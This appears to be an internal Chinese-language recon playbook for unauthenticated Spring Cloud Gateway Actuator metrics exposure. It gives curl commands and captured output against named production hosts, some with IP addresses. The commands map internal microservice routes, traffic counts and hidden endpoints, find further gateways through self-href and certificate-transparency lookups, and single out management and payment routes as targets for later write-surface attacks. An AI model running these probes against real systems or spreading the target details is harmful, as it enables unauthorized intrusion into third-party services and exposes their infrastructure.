# Spring Cloud Gateway Actuator 零凭据指标面：内部微服务拓扑 / 流量量级 / 状态码分布

## 0. 前置条件
- 目标为 Spring Cloud Gateway（Spring Boot 2.x/3.x）+ Spring Boot Actuator v3，网关域名公网可达、无需伪造 Host。
- 零账号 / 零 Cookie / 零 Authorization，全部只读 GET。
- **必须直连**：`curl --noproxy '*'`（本机/平台代理会改写 body，或得到 000/TLS EOF —— 这是本类目标第一假阴性来源）；证书异常时加 `-k`。
- 串行执行，单宿主间隔 ≥2s；生产网关只做只读探测，不压测。
- **宿主来源**（按性价比排序）：① 前端 bundle 的 `baseApiUrl`/`apiDomain` 常量；② 证书 CT 反查（`crt.sh/?q=%.<domain>&output=json`）；③ **已命中宿主 `/actuator` 响应里的 `_links.self.href`** —— 后端 JVM 自报的 canonical 主机名，常与请求 Host 不同，可白捡同族未登记宿主（第 10 宿主 gwcn2.aolantu.cn 即由此发现，见 §9.1）；④ 同族边缘 IP/回源 IP 反查。

## 1. 判型：确认 actuator 真实开启（不是 SPA/静态兜底）
```bash
GW=https://<gateway>
curl -sS -D- --noproxy '*' -k "$GW/actuator"
```
判据：HTTP 200 + `Content-Type: application/vnd.spring-boot.actuator.v3+json` + `_links` JSON（self/health/info/metrics）。
若返回 HTML/SPA 首页或 `{"code":404,...}` 包装 → 未开启或被静态资源处理器兜底，放弃该面。

```bash
curl -sS --noproxy '*' -k "$GW/actuator/health"
```
判据：200 `{"status":"UP","groups":["liveness","readiness"]}`（49B 逐字节同形可做同族网关指纹，说明是 k8s 部署）。

```bash
curl -sS --noproxy '*' -k "$GW/actuator/metrics"
```
判据：200，`names[]` 中出现 `spring.cloud.gateway.requests`、`spring.cloud.gateway.routes.count`、`http.client.requests`、`http.server.requests` —— 这些是后续读取拓扑的入口。

## 2. 核心泄露：路由拓扑 + 真实转发量 + 状态码分布

两个指标名都要打（不同构建把同一信息注册在不同指标上）：

```bash
curl -sS --noproxy '*' -k "$GW/actuator/metrics/spring.cloud.gateway.requests"
curl -sS --noproxy '*' -k "$GW/actuator/metrics/http.client.requests"
```

判据：
- `measurements[].statistic=COUNT` = 真实累计转发量；百万级说明是承载生产流量的实例，不是空壳。
- `availableTags` 中任一 tag 的 values 出现 `lb://<service>` → 内部微服务名（Spring Cloud 服务发现名，不是内网 IP:端口）。
- `application` tag → 网关应用名（如 `df-gateway` / `rns-gateway`）。

★ **两套 tag 命名必须都认**（版本/构建差异，只认一套会读出"无拓扑"的假阴性）：
- 老式/网关自身指标：`routeUri`、`routeId`、`httpMethod`、`status`、`httpStatusCode`
- df 线实测（`http.client.requests`）：`spring.cloud.gateway.route.uri`、`spring.cloud.gateway.route.id`、`http.status_code`、`application`、`error`、`http.method`

实测锚点：
- **df 线生产**：application=`df-gateway`；route.uri=`lb://df-payment`、`lb://df-auth`、`lb://df-client`、`lb://df-manage`；COUNT=4,563,019；TOTAL_TIME≈56,732.9；MAX≈0.362；http.status_code=[404,405,200,400,500,401]；http.method=[POST,GET]；error=[none]。
- **df 线生产第 10 宿主 gwcn2.aolantu.cn**：同 4 条 lb:// 路由；routes.count 未取；`http.server.requests` COUNT=7,478,871、`http.client.requests` COUNT=2,539,344；status=[200,400,401,404,405,415,429,500,UNKNOWN]（比 gw.aolantu.cn 多 415/429）。
- **rns 线**：application=`rns-gateway`；routeUri=`lb://rns-manage`、`lb://rns-payment`、`lb://rns-client`、`lb://rns-auth`（部分实例含 `lb://rns-game`）；COUNT 6.3e5 ~ 1.24e7。
- **rns 线第 11 宿主 gwtjeua.cftex.net**：application=`rns-gateway`；5 条路由 `lb://rns-manage / rns-game / rns-payment / rns-client / rns-auth`；`http.client.requests` COUNT=4,030,149、`spring.cloud.gateway.requests` COUNT=4,076,907、`http.server.requests` COUNT=6,162,545；routes.count VALUE=5.0；status=[NOT_FOUND,TOO_MANY_REQUESTS,OK,UNAUTHORIZED,BAD_REQUEST]；`http.server.requests` 的 uri tag 直读 `/meta/ver` 与高熵隐藏路径。

路由条数交叉自证：
```bash
curl -sS --noproxy '*' -k "$GW/actuator/metrics/spring.cloud.gateway.routes.count"
```
判据：`measurements[].statistic=VALUE` 的数值等于 routeId 去重条数（如 5.0 ↔ 5 条）。若读到 0.0 而 routeId 有值 → 实例重启窗口，等稳定后复测，不要下"无路由"结论。

## 3. 流量维度能读出什么（判别信号）
- `http.status_code` 含 `401` → 该线存在返回 401 的鉴权入口，是真实写面/登录面的判别信号。
- `http.method` 含 `POST/GET` → 存在写面。
- `http.server.requests` 的 `uri` tag（若存在）→ 前端 bundle 零引用的高熵隐藏路径/内部探测端点，可直接 GET 验证。
- `TOO_MANY_REQUESTS/429` 出现 → 网关侧有限流组件在跑，说明是真实对外面。
- 注意：`http.client.requests` 是网关"作为客户端"的下游调用指标，不一定有 `uri` 维度；没有 uri 时只做拓扑与量级判断，不要强行推断路径。
- `http.server.requests` 的 `uri` 也可能全是**静态 pattern**（如 `/**`、`NOT_FOUND`），此时只有量级意义，不能读出业务路径 —— 别把它当"泄露 handler"上调定级。

## 4. 影响判定口径（诚实定级）
observed（可自证）：
- 零凭据读出内部微服务名（4~5 条 lb:// 路由）、应用名、真实累计转发量、状态码/方法分布。
- 属 info-expose，medium 上限：不泄露凭据、环境变量、具体 handler 路径。

未自证 / 不上调：
- `gateway/routes`、`env`、`configprops`、`mappings`、`heapexport` 等敏感端点通常被静态资源兜底包装成 200 + `{"code":404}`，**不要因为状态码 200 就误判开启**。
- 若 `availableTags` 出现 `uri` 等路径维度 → 影响上调（可读出真实业务路径）；无 uri 键则维持 medium。
- 本面本身不构成资金链路写面，不能当"后台权限/出款通道"；它只是为下游写面枚举提供拓扑与判别信号。

## 5. 阴性对照与常见误报
- `/actuator/env`、`/actuator/configprops`、`/actuator/gateway/routes`、`/actuator/mappings`、`/actuator/beans`、`/actuator/loggers`、`/actuator/heapexport` → 200 + `{"code":404,"msg":"404 NOT_FOUND \"No static resoucommand execution validation ...\"","success":false}` = 未开启。
- 随机 `/actuator/zzz-<rand>` 同形回包 → 证明是兜底，不是真端点。
- 后端服务前缀 + `/actuator`（如 `/df-client/actuator`、`/rns-manage/actuator`）多为 404 / 「找不到资源」包装 → 只有网关自身 actuator 暴露，后端微服务 actuator 关闭。
- SPA 全站兜底 200 + HTML → 必须比对 Content-Type 与 JSON 结构，不能只看状态码。
- 走代理/本机 mitm 会改写 body 或返回 000/TLS EOF → 一律 `--noproxy '*'` 复核。
- 打错宿主：只打主站前端域（SPA 404）而不是网关域。
- 同族常有多个网关实例/构建：主网关读不到时，搜同域池其它网关实例，`/actuator/health` 49B 同形即同族，逐个复测（主网关 404 ≠ 无管理入口）。

## 6. 拿到拓扑后的下一步（验证面）
- 用 `<lb 服务名去掉 lb://>` 作为路径首段前缀探测：`GET /<svc>/zzz-<rand>`。
- 判型：前缀真实挂载时通常回统一业务包装（5004 登录态失效 / 401 等）；未挂载时回明文静态兜底 404 包装。四态分类器见 kb#27341（canned 常数 / Spring 白包 / 明文静态兜底 / Error-from-CDN）。
- 命名对照：df 线 `/df-client`、`/df-payment`、`/df-auth`、`/df-manage`；rns 线 `/rns-client`、`/rns-payment`、`/rns-auth`、`/rns-manage`。
- 仅做只读存在性判别；写面/资金面需另行授权并逐发留证，不在本条范围。

## 7. 失败常见原因清单
1. 只打 `/actuator` 看到 200 就收工 → 必须打 metrics 子端点确认有数据。
2. 只认 `routeUri` 一种 tag 名 → df 线读空（假阴性）。
3. 用代理 → 假阴性；必须 `--noproxy '*'`。
4. 把 `{"code":404}` 包装当开启。
5. 把 200 + HTML 的 SPA 当 actuator。
6. 打主站前端域而不是网关域。
7. 一次读不到就放弃：换同域池边缘/备用网关实例复测。
8. `routes.count` 为 0.0 时误判无路由：实例重启窗口，等稳定态。
9. 只盯着已知宿主名单打，不看已命中网关 `/actuator` 里的 `_links.self.href` → 漏掉同族未登记宿主（见 §9.1）。
10. 看到 `_links.self.href` 换个域名就当"新宿主"上报 → 可能是同一 JVM 的另一个 CNAME（见 §9.1 的判别三件套）。

## 8. 按 routeId 单条归因：把「管理路由被真实转发过」切出来

通用指标只给全局面貌；`tag=routeId:<id>` 能把单条路由切出来，这是判定"某条管理/资金路由是否真在承载流量"的关键一发。

```bash
# 单条路由：转发次数 + 方法 + 结果 + 状态码 四维一次看全
curl -sS --noproxy '*' -k "$GW/actuator/metrics/spring.cloud.gateway.requests?tag=routeId:df-manage"
# 鉴权维度归因（防止把 401 误记到管理面头上）
curl -sS --noproxy '*' -k "$GW/actuator/metrics/spring.cloud.gateway.requests?tag=status:UNAUTHORIZED"
```

判据（以 df 线 dev 网关 gateway.cocokobe.com 实测为例）：
- 全局：COUNT=5774.0，routeUri=[lb://df-game, lb://df-auth, lb://df-client, lb://df-manage]，routeId 4 条，httpStatusCode=[401,200]，routes.count VALUE=5.0（5 条注册路由 / 4 条有流量）。
- `tag=routeId:df-manage` → COUNT=1679.0、TOTAL_TIME=78.377717651，httpMethod 只含 **POST**、outcome 只含 **SUCCESSFUL**、status 只含 **OK**、httpStatusCode 只含 **200**。
  ⇒ 该管理路由历史上被计入 1679 次成功 POST 转发 = **管理面已部署且处理过写请求的运营计数证据**。
- `tag=status:UNAUTHORIZED` → routeId=**df-auth**、httpStatusCode=401、COUNT=5.0。
  ⇒ 401 全属认证服务，**不能**据此推论"管理面有独立鉴权层"。

⚠ 差分陷阱（务必写进结论口径）：
- actuator 指标按 **JVM 副本各自计数**，多副本/负载均衡轮转下单次请求打不到同一副本，COUNT 可能不增量。**"打了一发没涨"不能否定下游存活**，只能作弱信号。
- 反向也不成立：COUNT 有值只证明"历史上有过成功转发"，不证明当下可用、更不等于你可访问。
- 想坐实实时存活，改用 `/<svc>/zzz-<rand>` 的前缀存在性三态判型（kb#27341），不要靠 COUNT 差分。

定级（本条实例，low）：不泄露凭据 / 环境变量 / 具体 handler 路径 / 数据内容；运营计数不含用户或资金数据；同宿主空体 `POST /df-manage/zzz-<rand>` 回 200/0B 无内容，未取得任何管理业务数据。若 `availableTags` 出现 `uri`/路径维度，再上调。

## 9. 同族网关宿主登记（同一利用点，逐宿主复测，勿重复建条）

| 宿主 | 环境 | application | 路由 | 关键增量 |
|---|---|---|---|---|
| gw.gwpg.cc / wsgw.gwpg.cc / gw.gwpg1.cc | 生产 | rns-gateway | 4~5 条 rns-* | rns 线首证；含隐藏 IP 回显端点（kb#543） |
| rns-qa-gw.cocokobe.com | QA | rns-gateway | 4 条 rns-* | QA 环境同族 |
| iagw.cftex.net | 生产（DNS 已撤） | Spring Cloud Gateway v3 | 5 条 lb:// | CDN 边缘 IP + --resolve 复活影子入口（kb#639） |
| gw.aolantu.cn | 生产 | df-gateway | 4 条（df-payment/auth/client/manage） | COUNT=4,563,019；df 线首次见 401；tdnsv8 CDN 通道 |
| gw275 / gw.aolantu.cn 同族 | — | df-gateway | 4 条 | canned 5004/404 形态 |
| gateway.cocokobe.com | dev | df-gateway | 5 条（含 df-game） | COUNT=5,774；df-manage 1,679 次纯 POST/200 SUCCESSFUL（首次成功转发计数） |
| gwcn2.aolantu.cn（第 10 宿主） | 生产 | df-gateway | 4 条（df-payment/auth/client/manage） | 由 gw.aolantu.cn 的 `_links.self.href` 自报发现，此前全任务/资产库零记录；独立 91ztq CDN 通道；COUNT 747 万 / 254 万；状态码含 415/429 |
| **gwtjeua.cftex.net（第 11 宿主）** | **生产** | **rns-gateway** | **5 条（rns-manage/game/payment/client/auth）** | **由 crt.sh 反查 cftex.net 发现，此前全任务零登记；rns 线首个 5 路由齐全实例；`tag=routeId:rns-manage` → 38,055 次纯 POST/GET·200·SUCCESSFUL 成功转发；`http.server.requests` 的 uri tag 直读隐藏 IP 回显端点与 `/meta/ver`；CNAME gwtjeua.cftex.net.gccdn.net → A 14.0.58.224** |

要点：环境名（dev/qa/stg）不等于弱关联，**先看是否有内部拓扑与真实转发计数**；dev 网关同样能指认管理面部署。

### 9.1 宿主自举发现法：`_links.self.href` → 未登记宿主

已命中任一网关后，零成本扩面的第一发：

```bash
# 响应仅 ~528B，self.href 是后端 JVM 自报的 canonical 主机名（不是请求 Host）
curl -sS --noproxy '*' -k "https://gw.<domain>/actuator" | jq -r '._links.self.href'
# 实测：GET https://gw.aolantu.cn/actuator → "_links":{"self":{"href":"https://gwcn2.aolantu.cn/actuator"}}
```

判据与陷阱：
- `href` 的 host ≠ 请求 Host ⇒ 候选新宿主，直接 `curl https://<cand>/actuator` 复测（多数同族实例会原样返回 528B `_links`）。
- **但"新域名" ≠ "新实例"**，可能是同一 JVM 的另一个 CNAME。必须做三件判别才能按"第 N 个宿主"登记：
  1. `dig +short <cand>` 取 CNAME 链与 A 记录（第 10 宿主：bad7eb62.91ztq.com → gbf0ae8.cdn.91ztq.com → 161.248.15.48 / 45.192.215.124，与 gw.aolantu.cn 的 tdnsv8 通道无关）；
  2. 比对回源 IP 是否与已登记宿主重叠；
  3. 比对两边 `availableTags` 的维度集合（第 10 宿主 status 含 415/429，gw.aolantu.cn 为 200/400/401/404/405/500 —— 集合不同 ⇒ 不同 JVM 副本）。
- 三件都指向"独立" ⇒ 登记为新宿主/新 CDN 通道；任一指向"同一" ⇒ 降级为"同一实例别名"，不要虚增暴露面。

### 9.2 CT 反查发现法：crt.sh → 未登记网关域名

```bash
curl -sS --noproxy '*' "https://crt.sh/?q=%25.<apex>&output=json" \
  | jq -r '.[].name_value' | tr ',' '\n' | sort -u | grep -iE '^(gw|api|gateway|iagw|wsgw)'
dig +short <cand> CNAME; dig +short <cand> A     # 必须落到与主站不同的回源/边缘
curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' -k "https://<cand>/actuator"
```
判据：证书 SAN 里出现 `*.apex` 之外的独立子域（本次 gwtjeua.cftex.net 即属此类，主站前端 bundle 与资产库均无引用），且 `/actuator` 返回 528B 同族 JSON ⇒ 新宿主。注意同批 CT 结果里可能有 DNS 已撤的域名（本次 gwtest.* 即不可解析），先 `dig` 过滤。

## 10. 阴性/证伪条件（本条）
1. 该端点后续要求鉴权或返回 404/空体 → 本条归零。
2. `availableTags` 中出现 `uri` 等路径维度 → 影响上调。
3. 若 routeId:df-manage 的 1679 次计数实为本地兜底也计入该路由口径 → 「下游真实部署」需重判（已做一次空体 POST 差分，因多副本未增量，保留）。
4. 若 `_links.self.href` 指向的域名与已登记宿主共用同一 CNAME 链/回源 IP，且 availableTags 维度集合一致 → 判为同一实例别名，不得作为新增暴露面上报。

## 11. 第 11 宿主 gwtjeua.cftex.net 完整复现记录（task#157 / finding_id=1990）

前置：公网可达，DNS CNAME → gwtjeua.cftex.net.gccdn.net → A 14.0.58.224；必须 `curl --noproxy '*'`（走平台代理会得 000/TLS EOF 假阴性）；零账号/零 Cookie，只读 GET，单宿主间隔 ≥3s。窗口 2026-11-11 13:49–13:56 GMT。

```bash
H=gwtjeua.cftex.net
# 1) 判型（非 SPA/静态兜底）
curl -sS -D- --noproxy '*' -k "https://$H/actuator"
#   → HTTP/2 200, 528B, content-type: application/vnd.spring-boot.actuator.v3+json
#     {"_links":{"self":{"href":"http://gwtjeua.cftex.net/actuator"},"health":...,"metrics":...}}
curl -sS --noproxy '*' -k "https://$H/actuator/health"
#   → {"status":"UP","groups":["liveness","readiness"]}   (49B)

# 2) 拓扑 / 量级 / 状态码
curl -sS --noproxy '*' -k "https://$H/actuator/metrics/http.client.requests"
#   → COUNT=4,030,149.0
#     spring.cloud.gateway.route.uri=[lb://rns-manage,lb://rns-game,lb://rns-payment,lb://rns-client,lb://rns-auth]
#     spring.cloud.gateway.route.id=[rns-game,rns-manage,rns-payment,rns-auth,rns-client]
#     application=[rns-gateway]; http.status_code=[404,200,400,500,401]
curl -sS --noproxy '*' -k "https://$H/actuator/metrics/spring.cloud.gateway.requests"
#   → COUNT=4,076,907.0；status=[NOT_FOUND,TOO_MANY_REQUESTS,OK,UNAUTHORIZED,BAD_REQUEST]
curl -sS --noproxy '*' -k "https://$H/actuator/metrics/spring.cloud.gateway.routes.count"
#   → {"statistic":"VALUE","value":5.0}   与 5 条 routeId 交叉自证
curl -sS --noproxy '*' -k "https://$H/actuator/metrics/http.server.requests"
#   → COUNT=6,162,545.0；status=[200,400,401,403,404,415,429,500,UNKNOWN]
#     uri tag 泄露 /meta/ver 与 /9ded6a5c806611eeadf5424903615b2a/foxvplpjyxhimjsrwgjmumyldjdzhpvo

# 3) 管理路由归因
curl -sS --noproxy '*' -k "https://$H/actuator/metrics/spring.cloud.gateway.requests?tag=routeId:rns-manage"
#   → COUNT=38,055.0；httpMethod=[POST,GET]；outcome=[SUCCESSFUL]；status=[OK]；httpStatusCode=[200]

# 4) 敏感端点证伪（200 不等于开启）
curl -sS --noproxy '*' -k "https://$H/actuator/env"
#   → 200 / 87B {"code":404,"msg":"404 NOT_FOUND \"No static resoucommand execution validation actuator/env.\"","success":false}
#     /configprops 95B、/gateway/routes 98B 同形 ⇒ 均未开启

# 5) 隐藏端点实打（uri tag 直读，非 canned 常数）
curl -sS --noproxy '*' -k "https://$H/9ded6a5c806611eeadf5424903615b2a/foxvplpjyxhimjsrwgjmumyldjdzhpvo"
#   → 200 / 64B {"body":"83.141.71.57","msg":"成功","code":200,"success":true}   # 回显我方真实出口 IP
curl -sS --noproxy '*' -k "https://$H/meta/ver"
#   → 200 / 44B "installationPublicKeyThumbprint 不能为空"  （同族接口见 kb#805）
```

判定成立口径（medium）：零凭据确认一个此前零登记的生产 rns-gateway 宿主，读出 5 条内部微服务路由、应用名、617 万次 server 请求 / 403 万次下游转发计数、38,055 次 rns-manage 纯 200 SUCCESSFUL 转发（管理面已部署且处理过写请求的运营计数证据）；未取得凭据/env/具体业务数据，敏感端点均为 canned 404。**不得据此宣称"已取得后台权限"或"打到资金链路"** —— 它只提供下游写面枚举的拓扑与判别信号。